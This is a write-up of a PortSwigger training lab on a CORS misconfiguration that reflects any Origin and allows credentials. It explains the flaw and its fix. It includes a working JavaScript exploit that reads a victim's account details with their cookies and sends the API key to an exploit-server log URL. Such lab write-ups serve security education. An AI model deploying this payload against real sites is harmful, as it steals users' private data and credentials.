# PortSwigger Lab — CORS Vulnerability With Basic Origin Reflection

**Lab:** CORS vulnerability with basic origin reflection
**Category:** CORS (Cross-Origin Resource Sharing)
**Difficulty:** APPRENTICE
**Lab page:** https://portswigger.net/web-security/cors/lab-basic-origin-reflection-attack
**Instance:** https://0a250078046e886d8010859b00400022.web-security-academy.net/
**Solved:** 28 November 2026 — the victim's (administrator's) API key was exfiltrated and submitted; verified "Congratulations, you solved the lab!" banner on the instance home page.

## Vulnerability Type
CORS misconfiguration — the site reflects any `Origin` header in `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. That means any website the victim visits can make a cross-origin request to the lab's API using the victim's own session cookies and read the response.

## Objective
Read the victim's (administrator's) API key from `/accountDetails` via a cross-origin request and submit it as the solution.

## Solution
1. Logged in as `wiener:peter` and probed `/accountDetails`: with `Origin: https://evil.com` the response came back with `Access-Control-Allow-Origin: https://evil.com` and `Access-Control-Allow-Credentials: true` — the site reflects an arbitrary origin and allows credentials. The endpoint returns JSON containing the current user's `username` and `apikey`.
2. Stored this exploit HTML on the lab's exploit server (exploit-0ab4006c041188d2800484b201e9006e):
   ```html
   <script>
   var req = new XMLHttpRequest();
   req.onload = reqListener;
   req.open('get','https://0a250078046e886d8010859b00400022.web-security-academy.net/accountDetails',true);
   req.withCredentials = true;
   req.send();
   function reqListener() {
     location = 'https://exploit-0ab4006c041188d2800484b201e9006e.exploit-server.net/log?key=' + encodeURIComponent(this.responseText);
   };
   </script>
   ```
   The script makes a credentialed cross-origin request to `/accountDetails` and exfiltrates the response to the exploit server's access log.
3. Clicked "Deliver exploit to victim". The victim bot visited the exploit page, its browser sent the request with the administrator's session cookies, and the exploit-server log recorded the administrator's `/accountDetails` JSON (username `administrator`).
4. Submitted the exfiltrated API key via `POST /submitSolution` with `answer=<key>` → `{"correct":true}`; the home page banner confirmed the lab solved.
5. Note: `wiener`'s own API key was visible in my own session — it must NOT be submitted; only the victim's (administrator's) key counts.

## Practical Explanation
CORS is a browser rule, not a server rule: it decides which websites may read responses from your site. Reflecting any `Origin` plus `Access-Control-Allow-Credentials: true` is the worst combination — it tells the victim's browser to hand the response of a request made with the victim's cookies to any website that asks. The fix is to whitelist only trusted origins and never combine a wildcard/reflected origin with credentials.

## Lessons Learned
- A reflected `Access-Control-Allow-Origin` with credentials is a full account-takeover vector: the attacker's page reads the victim's data using the victim's own session.
- The exploit-server access log is the exfiltration channel: the victim's browser fetches a URL on the exploit server carrying the stolen data, and the log records it.
- Always verify with the "Congratulations, you solved the lab!" banner, not just with the request succeeding — and submit the VICTIM's key, not your own.
